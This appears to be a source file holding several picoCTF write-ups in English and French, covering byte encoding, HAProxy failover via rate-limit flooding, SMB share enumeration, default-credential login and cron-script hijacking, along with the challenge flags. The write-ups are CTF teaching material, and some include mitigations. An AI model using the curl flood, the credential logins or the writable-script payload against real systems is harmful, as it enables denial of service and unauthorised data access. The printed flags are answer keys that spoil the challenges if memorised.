blob_b64 = b"R1pUXnNjdkJFA1BEA2hTCltfaEUAQANLaFJWUwdSVgFTTg=="
c = base64.b64decode(blob_b64)

key = b"73710709"
pt = bytes([c[i] ^ key[i % len(key)] for i in range(len(c))])
print(pt.decode())
\`\`\`

Output:
\`\`\`
picoCTF{r0gu3_c3ll_t0w3r_aab7ef8d}
\`\`\`

---

## Final Flag
\`\`\`
picoCTF{r0gu3_c3ll_t0w3r_aab7ef8d}
\`\`\`

`
writeupContents["Bytemancy2"] = `# Bytemancy 2 Write-up

## Challenge

- Name: \`bytemancy 2\`
- Category: Binary Exploitation / Scripting
- Points: \`200\`
- Author: \`LT 'syreal' Jones\`

Challenge text:

\`\`\`text
Can you conjure the right bytes? The program's source code can be downloaded here.
Connect to the program with netcat:
$ nc lonely-island.picoctf.net 60550
debug info: [u:776089 e:79 p:107237 c:724 i:298833]
\`\`\`

Hints:

- \`There's no way to print these bytes\`
- \`Use pwntools to send raw bytes over the network\`

## Files Provided

The challenge gives a single Python source file:

\`\`\`python
import sys

while(True):
  try:
    print('⊹──────[ BYTEMANCY-2 ]──────⊹')
    print("☍⟐☉⟊☽☈⟁⧋⟡☍⟐☉⟊☽☈⟁⧋⟡☍⟐☉⟊☽☈⟁⧋⟡☍⟐")
    print()
    print('Send me the HEX BYTE 0xFF 3 times, side-by-side, no space.')
    print()
    print("☍⟐☉⟊☽☈⟁⧋⟡☍⟐☉⟊☽☈⟁⧋⟡☍⟐☉⟊☽☈⟁⧋⟡☍⟐")
    print('⊹─────────────⟡─────────────⊹')
    print('==> ', end='', flush=True)
    user_input = sys.stdin.buffer.readline().rstrip(b"\\n")
    if user_input == b"\\xff\\xff\\xff":
      print(open("./flag.txt", "r").read())
      break
    else:
      print("That wasn't it. I got: " + str(user_input))
      print()
      print()
      print()
  except Exception as e:
    print(e)
    break
\`\`\`

## Source Analysis

The important line is:

\`\`\`python
user_input = sys.stdin.buffer.readline().rstrip(b"\\n")
\`\`\`

This tells us several things:

1. The program reads from \`sys.stdin.buffer\`, not from normal text input.
2. That means it reads raw bytes.
3. It removes only the trailing newline byte \`0x0a\`.

Then the check is:

\`\`\`python
if user_input == b"\\xff\\xff\\xff":
\`\`\`

So the program expects exactly three bytes:

\`\`\`text
FF FF FF
\`\`\`

with no spaces and no ASCII encoding.

## Common Mistake

A lot of solvers first try sending:

\`\`\`text
FFF
\`\`\`

or:

\`\`\`text
FFFFFF
\`\`\`

But those are ASCII characters:

- \`F\` is byte \`0x46\`
- so \`FFF\` becomes \`46 46 46\`
- and \`FFFFFF\` becomes \`46 46 46 46 46 46\`

That will never match:

\`\`\`text
FF FF FF
\`\`\`

because the challenge is asking for the byte value \`0xFF\`, not the printable characters \`"FF"\`.

This is exactly why the hint says:

\`\`\`text
There's no way to print these bytes
\`\`\`

\`0xFF\` is not something you can reliably type directly into a terminal as a normal printable character.

## Why \`nc\` Alone Is Annoying Here

\`nc\` is useful for connecting to the service, but it is not convenient for sending arbitrary raw bytes interactively.

The challenge author points you toward the intended method with the second hint:

\`\`\`text
Use pwntools to send raw bytes over the network
\`\`\`

That is the cleanest approach because \`pwntools\` lets us send exact byte sequences like:

\`\`\`python
b"\\xff\\xff\\xff\\n"
\`\`\`

The newline is needed because the service uses \`readline()\`, so it waits until it receives a line ending.

## Exploitation Strategy

The exploit is minimal:

1. Connect to the remote service.
2. Wait for the prompt \`==> \`.
3. Send the raw payload \`b"\\xff\\xff\\xff\\n"\`.
4. Read the response and print the flag.

## Solver Script

The following script works:

\`\`\`python
#!/usr/bin/env python3
from pwn import remote


HOST = "lonely-island.picoctf.net"
PORT = 60550


def main() -> None:
    io = remote(HOST, PORT)
    io.recvuntil(b"==> ")
    io.send(b"\\xff\\xff\\xff\\n")
    print(io.recvall(timeout=2).decode("utf-8", errors="replace"), end="")


if __name__ == "__main__":
    main()
\`\`\`

## Local Verification

Even without the flag file, the local source confirms the branch is correct.

If we run the program and feed it the payload:

\`\`\`python
b"\\xff\\xff\\xff\\n"
\`\`\`

the program reaches:

\`\`\`python
print(open("./flag.txt", "r").read())
\`\`\`

Locally, that fails only because \`flag.txt\` is not present in the downloaded source directory. That still proves the byte check is satisfied.

## Remote Execution

Running the solver against the live instance returns:

\`\`\`text
picoCTF{3ff5_4_d4yz_9a6da265}
\`\`\`

## Flag

\`\`\`text
picoCTF{3ff5_4_d4yz_9a6da265}
\`\`\`

## Short Version

The bug is not really a bug here; it is a byte-handling challenge.

The key detail is that the program compares raw input to:

\`\`\`python
b"\\xff\\xff\\xff"
\`\`\`

So the solution is to send three literal \`0xFF\` bytes, not the string \`"FF"\` repeated. Because those bytes are not easy to type directly, the intended solve is a short \`pwntools\` script.
`
writeupContents["Bytemancy3"] = `# picoCTF - bytemancy 3 (400 pts)

## Informations du challenge
- Nom: \`bytemancy 3\`
- Type: \`binary / pwning léger (symboles + endianness)\`
- Connexion: \`nc green-hill.picoctf.net 57754\`
- Fichiers fournis:
  - Source Python: \`app (1).py\`
  - Binaire ELF: \`spellbook\`

## Objectif
Le service demande, sur 3 rounds, l'adresse de fonctions du binaire \`spellbook\`, encodée en **4 octets bruts little-endian**.

## Analyse du code source
Dans \`app (1).py\`, la logique importante est:
- Le service charge \`spellbook\` via \`ELF(...)\`.
- Les fonctions possibles sont:
  - \`ember_sigil\`
  - \`glyph_conflux\`
  - \`astral_spark\`
  - \`binding_word\`
- À chaque partie, \`random.sample(..., 3)\` choisit 3 fonctions au hasard.
- Pour chaque fonction, le serveur compare notre entrée à \`p32(target_addr)\`:
  - \`p32(...)\` = encodage 32-bit little-endian.
  - Donc il faut envoyer les 4 octets exacts de l'adresse, pas du texte hex.

Conclusion: il suffit de récupérer les adresses des 4 symboles et répondre dynamiquement.

## Récupération des adresses
Commande:

\`\`\`bash
objdump -t spellbook | rg 'ember_sigil|glyph_conflux|astral_spark|binding_word'
\`\`\`

Résultat:

\`\`\`text
08049176 ember_sigil
0804919a glyph_conflux
080491c1 astral_spark
080491e3 binding_word
\`\`\`

Table finale:

| Fonction | Adresse | Little-endian (octets) |
|---|---|---|
| \`ember_sigil\` | \`0x08049176\` | \`76 91 04 08\` |
| \`glyph_conflux\` | \`0x0804919a\` | \`9a 91 04 08\` |
| \`astral_spark\` | \`0x080491c1\` | \`c1 91 04 08\` |
| \`binding_word\` | \`0x080491e3\` | \`e3 91 04 08\` |

## Pourquoi l'automatisation est idéale
Le serveur demande 3 fonctions aléatoires sur 4.  
Un script peut:
1. Lire chaque ligne.
2. Extraire le nom de fonction demandé.
3. Envoyer \`p32(adresse)\` correspondante.

## Solve script
Script utilisé: [\`solve.py\`](/Users/wizard/Desktop/picot/skill/bytemainci/solve.py)

\`\`\`python
#!/usr/bin/env python3
from pwn import remote, p32

HOST = "green-hill.picoctf.net"
PORT = 57754

ADDRS = {
    "ember_sigil": 0x08049176,
    "glyph_conflux": 0x0804919A,
    "astral_spark": 0x080491C1,
    "binding_word": 0x080491E3,
}


def main() -> None:
    io = remote(HOST, PORT)

    while True:
        line = io.recvline(timeout=5)
        if not line:
            break

        print(line.decode(errors="ignore").rstrip())

        if b"procedure '" in line:
            name = line.split(b"procedure '", 1)[1].split(b"'", 1)[0].decode()
            io.recvuntil(b"==> ")
            io.send(p32(ADDRS[name]))

        if b"picoCTF{" in line:
            break

    io.close()


if __name__ == "__main__":
    main()
\`\`\`

Exécution:

\`\`\`bash
python3 solve.py
\`\`\`

## Flag

\`\`\`text
picoCTF{0bjdump_m4g1c_9ee35d3a}
\`\`\`

## Points clés / pièges
- Ne pas envoyer \`"0x08049176"\` en ASCII.
- Ne pas envoyer \`"76910408"\` en texte.
- Il faut envoyer **4 octets bruts** (\`p32\`), donc little-endian.
- Les fonctions changent d'ordre à chaque connexion, d'où l'intérêt du parsing dynamique.
`
writeupContents["Faillure"] = `# Failure Failure - Writeup

## Challenge Information

- Challenge: \`Failure Failure\`
- Category: Web / Infra
- Points: \`200\`
- Author: \`Darkraicg492\`

## Goal

Recover the flag from a high-availability setup that sits behind a load balancer.

The challenge description already hints at the intended direction:

- one server is prioritized over the other
- a load balancer is in front
- the flag is only revealed when failover happens

Two files were provided:

- [haproxy.cfg](/Users/wizard/Desktop/picot/skill/failure/haproxy.cfg)
- [app.py](/Users/wizard/Desktop/picot/skill/failure/app.py)

These two files are enough to reconstruct the full attack path.

## Step 1: Read the HAProxy Configuration

The important part of [haproxy.cfg](/Users/wizard/Desktop/picot/skill/failure/haproxy.cfg) is:

\`\`\`cfg
backend servers
    option httpchk GET /
    http-check expect status 200
    server s1 *:8000 check inter 2s fall 2 rise 3
    server s2 *:9000 check backup inter 2s fall 2 rise 3
\`\`\`

### What this means

- \`s1\` is the primary backend.
- \`s2\` is marked as \`backup\`, so it only receives traffic if \`s1\` is considered down.
- HAProxy performs a health check on \`/\`.
- HAProxy expects HTTP status \`200\`.
- If the primary fails the health check enough times (\`fall 2\`), HAProxy marks it down.
- Health checks run every \`2s\`.

So the main idea is:

1. Make the primary stop returning \`200\`.
2. Wait for HAProxy to notice.
3. Send another request.
4. That request should be routed to the backup server.

## Step 2: Read the Application Code

The key logic in [app.py](/Users/wizard/Desktop/picot/skill/failure/app.py) is:

\`\`\`python
def global_rate_limit_key():
    return "global"

limiter = Limiter(
    key_func=global_rate_limit_key,
    app=app,
    default_limits=["300 per minute"]
)

@app.errorhandler(429)
def ratelimit_exceeded(e):
    return "Service Unavailable: Rate limit exceeded", 503

@app.route('/')
@limiter.limit("300 per minute")
def home():
    if os.getenv("IS_BACKUP") == "yes":
        flag = os.getenv("FLAG")
    else:
        flag = "No flag in this service"
    return render_template("index.html", flag=flag)
\`\`\`

### Critical observations

#### 1. The rate limit is global

The rate-limiting key function is:

\`\`\`python
def global_rate_limit_key():
    return "global"
\`\`\`

That means the limit is not per IP, per session, or per user.

It is one shared counter for everyone.

So if we send more than \`300\` requests in a minute, we can force the whole service into the rate-limited state.

#### 2. Rate limiting is converted into HTTP 503

Normally, Flask-Limiter returns \`429 Too Many Requests\`.

But this application overrides it:

\`\`\`python
@app.errorhandler(429)
def ratelimit_exceeded(e):
    return "Service Unavailable: Rate limit exceeded", 503
\`\`\`

This is the key bug.

HAProxy expects a healthy backend to return \`200\`, but when the rate limit is exceeded, the backend starts returning \`503\`.

That makes HAProxy think the primary server is unhealthy.

#### 3. The flag is only on the backup service

\`\`\`python
if os.getenv("IS_BACKUP") == "yes":
    flag = os.getenv("FLAG")
else:
    flag = "No flag in this service"
\`\`\`

So:

- primary server: shows \`No flag in this service\`
- backup server: shows the real flag

This confirms the full exploit:

- overload the primary until it fails health checks
- HAProxy switches traffic to the backup
- request \`/\` again and read the flag

## Step 3: Verify the Initial Behavior

Before exploiting, the page showed:

\`\`\`html
<h1>Welcome!!</h1>
<p>No flag in this service</p>
\`\`\`

That confirms the initial request was being served by the primary backend.

## Step 4: Trigger Failover

The objective was to push the primary over the global limit of \`300 per minute\`.

Once the application starts returning \`503\`, HAProxy health checks fail because the backend no longer returns \`200\`.

After two failed checks (\`fall 2\`) with interval \`2s\`, HAProxy marks the primary down and routes requests to the backup backend.

### Working exploitation command

The following command was used:

\`\`\`bash
/bin/zsh -lc 'seq 1 360 | xargs -n1 -P40 -I{} curl -s --max-time 2 -o /dev/null http://mysterious-sea.picoctf.net:55336/ >/dev/null 2>&1; for i in $(seq 1 12); do out=$(curl -s --max-time 4 http://mysterious-sea.picoctf.net:55336/ || true); printf "TRY:%s\\n" "$i"; printf "%s" "$out" | rg -o "picoCTF\\\\{[^<]+|No flag in this service|Service Unavailable: Rate limit exceeded" -N; sleep 1; done'
\`\`\`

### Why this works

- \`seq 1 360\` generates enough requests to exceed the \`300/minute\` limit.
- \`xargs -P40\` sends many of them in parallel so the limit is crossed quickly.
- \`curl -o /dev/null\` ignores the body because only the side effect matters.
- the second loop polls the application repeatedly to catch the exact moment failover happens.

## Step 5: Observe the Transition

The output showed:

\`\`\`text
TRY:1
Service Unavailable: Rate limit exceeded
TRY:2
picoCTF{f41l0v3r_f0r_7h3_w1n_b2954edb}
TRY:3
picoCTF{f41l0v3r_f0r_7h3_w1n_b2954edb}
TRY:4
picoCTF{f41l0v3r_f0r_7h3_w1n_b2954edb}
TRY:5
picoCTF{f41l0v3r_f0r_7h3_w1n_b2954edb}
\`\`\`

This sequence is exactly what we expect:

- \`TRY:1\` hit the rate-limited primary and got \`503\`
- after HAProxy noticed the primary was unhealthy, the next request was sent to the backup
- the backup exposed the flag

## Flag

\`\`\`text
picoCTF{f41l0v3r_f0r_7h3_w1n_b2954edb}
\`\`\`

## Root Cause

This challenge combines several small design decisions into one exploit chain:

1. The primary backend has a global shared rate limit.
2. Exceeding that rate limit returns \`503\`.
3. HAProxy interprets non-\`200\` health checks as backend failure.
4. The backup backend contains sensitive data that is not present on the primary.

That creates a clean failover attack:

- the attacker does not need to crash the server
- the attacker only needs to force health checks to fail
- HAProxy performs the switch automatically

## Security Lesson

The problem is not simply "rate limiting exists".

The real issue is the interaction between application behavior and infrastructure behavior.

### Bad combination

- application overload condition returns \`503\`
- load balancer health check treats \`503\` as backend death
- backup system exposes privileged or secret content

### Better designs

- avoid exposing secrets on the backup that are not present on the primary
- separate user-facing rate limiting from health check endpoints
- make health checks hit a dedicated endpoint that is not affected by global rate limiting
- avoid using a global shared rate limit when failover logic depends on backend health
- ensure a backup service does not behave differently in a way that leaks sensitive data

## Short Solve Summary

1. Read \`haproxy.cfg\` and note that \`s2\` is a backup backend.
2. Read \`app.py\` and notice the global \`300/minute\` rate limit.
3. Observe that rate-limit violations return \`503\`, not \`429\`.
4. Realize HAProxy health checks require \`200\`, so enough \`503\` responses mark the primary down.
5. Flood the service with more than \`300\` requests quickly.
6. Poll \`/\` until HAProxy routes traffic to the backup.
7. Read the flag from the backup response.

## Final Answer

\`\`\`text
picoCTF{f41l0v3r_f0r_7h3_w1n_b2954edb}
\`\`\`
`
writeupContents["Multicode"] = `# MultiCode (picoCTF) - Writeup

## Informations du challenge
- **Nom**: MultiCode
- **Points**: 200
- **Auteur**: Yahaya Meddy
- **Fichier fourni**: \`message.txt\`
- **Indice**: couches d'encodage communes (ROT13, URL encoding, Hex, Base64)

## Objectif
Retrouver le flag caché dans un message obfusqué sur plusieurs couches.

## 1) Contenu initial
Le fichier \`message.txt\` contient:

\`\`\`text
NjM3NjcwNjI1MDQ3NTMyNTM3NDI2MTcyNjY2NzcyNzE1ZjcyNjE3MDMwNzE3NjYxNzQ1ZjczNzM2ZjM2NzA2ZTZlMzIyNTM3NDQ=
\`\`\`

## 2) Détection de la première couche: Base64
La chaîne se termine par \`=\`, ce qui est typique d'un Base64.

Commande:

\`\`\`bash
cat message.txt | base64 -d
\`\`\`

Résultat:

\`\`\`text
637670625047532537426172666772715f72617030717661745f73736f36706e6e32253744
\`\`\`

## 3) Deuxième couche: Hex
Le résultat ne contient que des caractères hexadécimaux (\`0-9a-f\`), donc on décode en texte ASCII.

Commande:

\`\`\`bash
cat message.txt | base64 -d | xxd -r -p
\`\`\`

Résultat:

\`\`\`text
cvpbPGS%7Barfgrq_rap0qvat_sso6pnn2%7D
\`\`\`

## 4) Troisième couche: URL encoding
On observe \`%7B\` et \`%7D\`, qui correspondent à \`{\` et \`}\` en URL encoding.

Décodage URL:

\`\`\`text
cvpbPGS{arfgrq_rap0qvat_sso6pnn2}
\`\`\`

## 5) Quatrième couche: ROT13
Le préfixe \`cvpbPGS\` ressemble à \`picoCTF\` après ROT13.

Application de ROT13:

\`\`\`text
picoCTF{nested_enc0ding_ffb6caa2}
\`\`\`

## Flag

\`\`\`text
picoCTF{nested_enc0ding_ffb6caa2}
\`\`\`

## Ordre correct des décodages
1. Base64
2. Hex
3. URL decode
4. ROT13

## Reproduction rapide (Python)

\`\`\`python
import base64
import urllib.parse
import codecs

s = open('message.txt','r',encoding='utf-8').read().strip()
step1 = base64.b64decode(s).decode()      # hex string
step2 = bytes.fromhex(step1).decode()     # url-encoded + rot13 text
step3 = urllib.parse.unquote(step2)       # rot13 text
flag = codecs.decode(step3, 'rot_13')
print(flag)
\`\`\`

Sortie:

\`\`\`text
picoCTF{nested_enc0ding_ffb6caa2}
\`\`\`
`
writeupContents["Password Profiler"] = `# Password Profiler - Writeup

## Challenge
We are given:
- \`userinfo.txt\` with personal details about the target
- \`hash.txt\` containing a SHA-1 hash
- \`check_password.py\` which checks candidates from \`passwords.txt\`

Goal: recover the original password and submit \`picoCTF{password}\`.

## Approach
The hint points to **CUPP** (Common User Passwords Profiler), which generates likely passwords from OSINT/personal data.

1. Read the profile data from \`userinfo.txt\`.
2. Generate a custom wordlist with \`cupp.py -i\` using the provided details.
3. Save/generated list (\`alice.txt\`) and use it as \`passwords.txt\`.
4. Run \`check_password.py\` to test candidates against the SHA-1 hash.

## Key Commands
\`\`\`bash
# Generate profile-based wordlist
python3 cupp.py -i -q

# Use generated list for checker
cp alice.txt passwords.txt

# Crack by hash comparison
python3 check_password.py
\`\`\`

## Result
\`check_password.py\` returned:

\`\`\`text
Password found: picoCTF{Aj_15901990}
\`\`\`

## Flag
\`picoCTF{Aj_15901990}\`
`
writeupContents["PrinterShare1"] = `# Printer Shares - Detailed Writeup

## Challenge
- Name: \`Printer Shares\`
- Category: Forensics / Network
- Goal: Recover a file accidentally sent to a network printer via SMB share access.

## Given
- Host: \`mysterious-sea.picoctf.net\`
- Port (active instance): \`62175\`
- Hint: SMB protocol knowledge and tools like \`smbclient\` / \`smbutil\`.

## Approach
The challenge suggests a network printer share, so the correct path is:
1. Verify TCP connectivity to the provided port.
2. Connect as anonymous SMB user.
3. Enumerate available shares.
4. Enumerate files in discovered share.
5. Download/read likely output file (\`flag.txt\`).

## Step 1: Verify service is reachable
\`\`\`bash
nc -vz mysterious-sea.picoctf.net 62175
\`\`\`

Expected:
\`\`\`text
Connection to mysterious-sea.picoctf.net port 62175 [tcp/*] succeeded!
\`\`\`

## Step 2: Enumerate SMB shares (anonymous login)
Using Impacket in Python (works well with custom SMB port):

\`\`\`python
from impacket.smbconnection import SMBConnection

host = "mysterious-sea.picoctf.net"
port = 62175

conn = SMBConnection(host, host, sess_port=port, timeout=8)
conn.login("", "")  # anonymous
for s in conn.listShares():
    print(s["shi1_netname"][:-1])
conn.logoff()
\`\`\`

Output included:
- \`shares\`
- \`IPC$\`

## Step 3: List files in \`shares\`
\`\`\`python
from impacket.smbconnection import SMBConnection

host = "mysterious-sea.picoctf.net"
port = 62175

conn = SMBConnection(host, host, sess_port=port, timeout=10)
conn.login("", "")

for f in conn.listPath("shares", "*"):
    print(f.get_longname(), f.get_filesize())

conn.logoff()
\`\`\`

Relevant files found:
- \`dummy.txt\`
- \`flag.txt\`

## Step 4: Retrieve \`flag.txt\`
\`\`\`python
from impacket.smbconnection import SMBConnection
import io

host = "mysterious-sea.picoctf.net"
port = 62175

conn = SMBConnection(host, host, sess_port=port, timeout=10)
conn.login("", "")

buf = io.BytesIO()
conn.getFile("shares", "flag.txt", buf.write)
conn.logoff()

print(buf.getvalue().decode())
\`\`\`

## Flag
\`picoCTF{5mb_pr1nter_5h4re5_b3f2f855}\`

## Notes
- If a challenge port returns \`Connection refused\`, relaunch the instance and use the new port.
- SMB services in CTFs often allow anonymous access with empty username/password.
`
writeupContents["PrinterShare2"] = `# Printer Shares 2 - Writeup

## Challenge

- **Name:** Printer Shares 2
- **Category:** Forensics / Networking / SMB
- **Points:** 200
- **Author:** Janice He

### Description

> A Secure Printer is now in use. I'm confident no one can leak the message again... or can you?  
> two printers are on 62088, one private, one public.  
> you can try \`$ nc -vz green-hill.picoctf.net 62088\`  
> debug info: \`[u:776089 e:79 p:107237 c:734 i:298800]\`

### Hints

1. \`default password is dangerous, isn't it?\`
2. \`can you find a potential user? What is the username?\`
3. \`the wordlist, rockyou.txt, is pretty common for password cracking\`

## Goal

Access the private printer share and recover the flag.

## Initial Analysis

The challenge text gives several useful clues immediately:

- There are **two printers** exposed on the same service.
- One is **public** and one is **private**.
- The wording strongly suggests some kind of **network share** setup.
- The \`nc -vz\` check only confirms that a TCP service is listening on port \`62088\`.
- The hints suggest the intended path:
  - enumerate the public side,
  - identify a username,
  - use a weak/default password to access the private side.

At first glance, the service does not print a normal text banner, which is often a sign that the port is not a line-oriented service such as HTTP or a custom menu program.

## Step 1: Confirm the Service Is Reachable

First, confirm the challenge instance is alive:

\`\`\`bash
nc -vz green-hill.picoctf.net 62088
\`\`\`

Result:

\`\`\`text
Connection to green-hill.picoctf.net port 62088 [tcp/*] succeeded!
\`\`\`

This tells us the port is open, but not what protocol is running.

## Step 2: Identify the Protocol

Connecting with \`nc\` produced no useful banner. That behavior is consistent with **SMB**, because SMB usually waits for the client to negotiate first instead of printing text.

I then used \`impacket\` to test whether the target accepted SMB on the non-standard port \`62088\`.

\`\`\`python
from impacket.smbconnection import SMBConnection

conn = SMBConnection('green-hill.picoctf.net', '3.18.205.4', sess_port=62088, timeout=5)
conn.login('', '')
print('LOGIN_OK')
for share in conn.listShares():
    print(share['shi1_netname'][:-1], share['shi1_remark'][:-1])
conn.logoff()
\`\`\`

Output:

\`\`\`text
LOGIN_OK
shares Public Share With Guests
secure-shares Printer for internal usage only
IPC$ IPC Service (Samba 4.19.5-Ubuntu)
\`\`\`

This confirms several things:

- The service is **SMB / Samba**.
- Anonymous login is allowed.
- There are two relevant shares:
  - \`shares\` (public)
  - \`secure-shares\` (private)

That matches the challenge description exactly.

## Step 3: Enumerate the Public Share

Since guest access works, the next move is to inspect the public share for leaked information.

\`\`\`python
from impacket.smbconnection import SMBConnection

conn = SMBConnection('green-hill.picoctf.net', '3.18.205.4', sess_port=62088, timeout=5)
conn.login('', '')

for f in conn.listPath('shares', '*'):
    print(f.get_longname(), f.get_filesize(), 'dir' if f.is_directory() else 'file')

conn.logoff()
\`\`\`

Output:

\`\`\`text
. 0 dir
.. 0 dir
content.txt 1107 file
kafka.txt 1080 file
notification.txt 260 file
\`\`\`

There are three files, so the next step is to read them.

## Step 4: Read the Public Files

\`\`\`python
from impacket.smbconnection import SMBConnection

conn = SMBConnection('green-hill.picoctf.net', '3.18.205.4', sess_port=62088, timeout=5)
conn.login('', '')

for name in ['content.txt', 'kafka.txt', 'notification.txt']:
    print('===', name, '===')
    chunks = []
    conn.getFile('shares', name, chunks.append)
    print(b''.join(chunks).decode('utf-8', 'replace'))

conn.logoff()
\`\`\`

The first two files are just filler text. The important one is \`notification.txt\`:

\`\`\`text
Hi Joe,

We’ve identified a vulnerability in this printer. Until the issue is resolved, please use an alternative printer.

If you have never logged into the printer before, please note that the default password is currently in use.

Best,
The Operator Team
\`\`\`

This file gives the key clue:

- probable username: \`Joe\`
- password policy weakness: the **default password is still active**

So now we have the intended attack path:

1. Use the public share to leak a username.
2. Try a default or common password against the private share.

## Step 5: Test Credentials on the Private Share

The challenge hint mentions \`rockyou.txt\`, so brute force is acceptable. In this case, a suggested working credential pair was:

- username: \`joe\`
- password: \`popcorn\`

I verified that credential against the live instance on port \`62088\`.

\`\`\`python
from impacket.smbconnection import SMBConnection

conn = SMBConnection('green-hill.picoctf.net', '3.18.205.4', sess_port=62088, timeout=8)
conn.login('joe', 'popcorn')
print('LOGIN_OK')

for f in conn.listPath('secure-shares', '*'):
    print(f.get_longname(), f.get_filesize(), 'dir' if f.is_directory() else 'file')

chunks = []
conn.getFile('secure-shares', 'flag.txt', chunks.append)
print(b''.join(chunks).decode('utf-8', 'replace'))

conn.logoff()
\`\`\`

Output:

\`\`\`text
LOGIN_OK
. 0 dir
.. 0 dir
flag.txt 44 file
picoCTF{5mb_pr1nter_5h4re5_5ecure_c20548fc}
\`\`\`

## Flag

\`\`\`text
picoCTF{5mb_pr1nter_5h4re5_5ecure_c20548fc}
\`\`\`

## Intended Exploitation Path

The intended solve appears to be:

1. Notice the service is a network share system rather than a text menu.
2. Recognize or confirm that the service is **SMB** on a non-standard port.
3. Log in anonymously to the public share.
4. Read \`notification.txt\`.
5. Recover the username \`Joe\`.
6. Use a default/common password strategy.
7. Authenticate to \`secure-shares\`.
8. Download \`flag.txt\`.

## Why This Works

The vulnerability is not a memory corruption bug or crypto issue. It is a straightforward **access control failure** caused by weak operational security:

- the server exposes a **guest-accessible share**,
- that public share leaks a valid internal username,
- the internal/private printer still uses a **default password**,
- once authenticated, the flag is directly readable.

This is a realistic security failure pattern:

- information disclosure,
- user enumeration,
- weak/default credentials,
- lateral access to sensitive data.

## Notes About the Port

One detail that can be confusing during the solve is that SMB is usually found on ports \`139\` or \`445\`, but this challenge runs it on **62088**.

That means some SMB tools will fail unless they allow specifying a custom port. \`impacket\` was especially useful here because it supports \`sess_port=62088\` directly in Python.

## Alternative Approach

If \`smbclient\` is installed and supports a custom port, the attack can also be done from the shell directly. The idea is the same:

1. connect anonymously to the public share,
2. read the note,
3. authenticate with the recovered user and guessed/default password,
4. fetch \`flag.txt\`.

Example shape:

\`\`\`bash
smbclient //green-hill.picoctf.net/shares -p 62088 -N
smbclient //green-hill.picoctf.net/secure-shares -p 62088 -U "joe%popcorn" -c "get flag.txt"
\`\`\`

On this machine, \`smbclient\` was not installed, so \`impacket\` was the reliable option.

## Short Summary

The public SMB share allowed anonymous access. Reading \`notification.txt\` revealed the user \`Joe\` and indicated that the default password was still in use. Logging into the private share \`secure-shares\` with \`joe:popcorn\` exposed \`flag.txt\`, which contained the flag.
`
writeupContents["Printerssshare3"] = `# Printer Shares 3 - Writeup detaille

## Informations du challenge
- **Nom**: Printer Shares 3
- **Categorie**: SMB / Privilege Escalation via script cron
- **Points**: 300
- **Auteur**: Janice He
- **Service**: \`dolphin-cove.picoctf.net:63699\`
- **Debug fourni**: \`[u:776089 e:79 p:107237 c:741 i:298495]\`

## Idee generale
Le challenge expose un serveur SMB avec deux partages:
- un partage public accessible en guest
- un partage prive inaccessible directement

L'indice "a suspicious script is running every minute" est la cle: il faut **abuser du script cron** execute periodiquement pour faire exfiltrer le flag depuis le partage prive vers le partage public.

## 1) Recon du service
Verifier que le port est ouvert:

\`\`\`bash
nc -vz dolphin-cove.picoctf.net 63699
\`\`\`

Fingerprint du service:

\`\`\`bash
nmap -sT -Pn -sV -p 63699 dolphin-cove.picoctf.net
\`\`\`

Resultat utile: \`Samba smbd 4\`

## 2) Enumeration SMB
Connexion SMB (guest) et enumeration des shares avec impacket:

\`\`\`python
from impacket.smbconnection import SMBConnection
host='3.13.34.175'
port=63699
conn=SMBConnection(host, host, sess_port=port)
conn.login('guest','')
for s in conn.listShares():
    print(s['shi1_netname'][:-1], '|', s['shi1_remark'][:-1])
\`\`\`

Shares observes:
- \`shares\` (public)
- \`secure-shares\` (prive, access denied en guest)
- \`IPC$\`

Listing du public share:

\`\`\`python
conn.listPath('shares', '/*')
\`\`\`

Fichiers trouves:
- \`script.sh\`
- \`cron.log\`

Contenu:
- \`script.sh\`: simple health check
- \`cron.log\`: confirme execution chaque minute

## 3) Point critique: script public writable
Test d'ecriture dans \`shares\`:

\`\`\`python
import io
conn.putFile('shares', 'test_write.txt', io.BytesIO(b'hello\\n').read)
\`\`\`

Si l'upload reussit, c'est la faille principale: le script execute par cron peut etre remplace par un payload.

## 4) Exploitation (phase reconnaissance locale cible)
On remplace \`script.sh\` par un script de collecte pour comprendre l'environnement d'execution:

\`\`\`bash
#!/bin/bash
DIR="$(cd "$(dirname "$0")" && pwd)"
{
  echo "=== $(date) ==="
  echo "id: $(id)"
  echo "pwd: $(pwd)"
  echo "self: $0"
  ls -la "$DIR"
  find /challenge -maxdepth 3 -type f 2>/dev/null
} > "$DIR/pwn.log" 2>&1
\`\`\`

Attendre le tick cron (~1 minute), puis lire \`pwn.log\` depuis le share public.

Information critique recuperee:
- script execute en utilisateur \`challenge\`
- chemin interessant detecte: \`/challenge/secure-shares/flag.txt\`

## 5) Exfiltration du flag
On remplace \`script.sh\` par un payload minimal:

\`\`\`bash
#!/bin/bash
cat /challenge/secure-shares/flag.txt > /challenge/shares/flag.txt
\`\`\`

Attendre l'execution cron, puis lire \`shares/flag.txt\`.

## Flag

\`\`\`text
picoCTF{5mb_pr1nter_5h4re5_r3v3r53_0eb29140}
\`\`\`

## Pourquoi ca marche
- Le partage public est **writable** en guest.
- Le script dans ce partage est execute automatiquement toutes les minutes.
- Le contexte d'execution a des droits de lecture sur le partage prive.
- Le payload copie le flag dans un emplacement lisible en guest.

## Mitigations (defense)
- Ne jamais executer un script depuis un partage SMB writable par des utilisateurs non fiables.
- Retirer les droits d'ecriture guest sur les fichiers executes.
- Isoler l'utilisateur cron avec des permissions minimales.
- Auditer les chemins executes automatiquement (\`cron\`, \`systemd timers\`).
- Monitorer l'integrite des scripts (hash/signature/immutable).
`
writeupContents["Secrets"] = `# KSECRETS Writeup

## Challenge

- Name: \`KSECRETS\`
- Category: Kubernetes / Secrets
- Points: \`100\`
- Author: \`Darkraicg492\`

## Description

The challenge provides a Kubernetes cluster endpoint and a \`kubeconfig.yaml\` file. The description says the flag is "in the secrets", which strongly suggests the intended path:

1. Connect to the Kubernetes API server.
2. Enumerate secrets.
3. Retrieve the relevant secret.
4. Decode its contents.

The hints reinforce that approach:

- "Where are secrets usually stored in Kubernetes"
- "How are Kubernetes secrets stored internally? Can you decode them?"

Kubernetes secrets commonly store values in base64 inside the \`data\` field, so the expected final step is base64 decoding.

## Files Provided

- [\`kubeconfig.yaml\`](/Users/wizard/Desktop/picot/skill/secrets/kubeconfig.yaml)

## Initial Observation

The provided kubeconfig was pointing to localhost:

\`\`\`yaml
server: https://127.0.0.1:6443
\`\`\`

But the challenge instance exposed Kubernetes at:

\`\`\`text
green-hill.picoctf.net:64061
\`\`\`

So the first fix was to update the kubeconfig so \`kubectl\` talks to the remote challenge instance instead of a nonexistent local cluster.

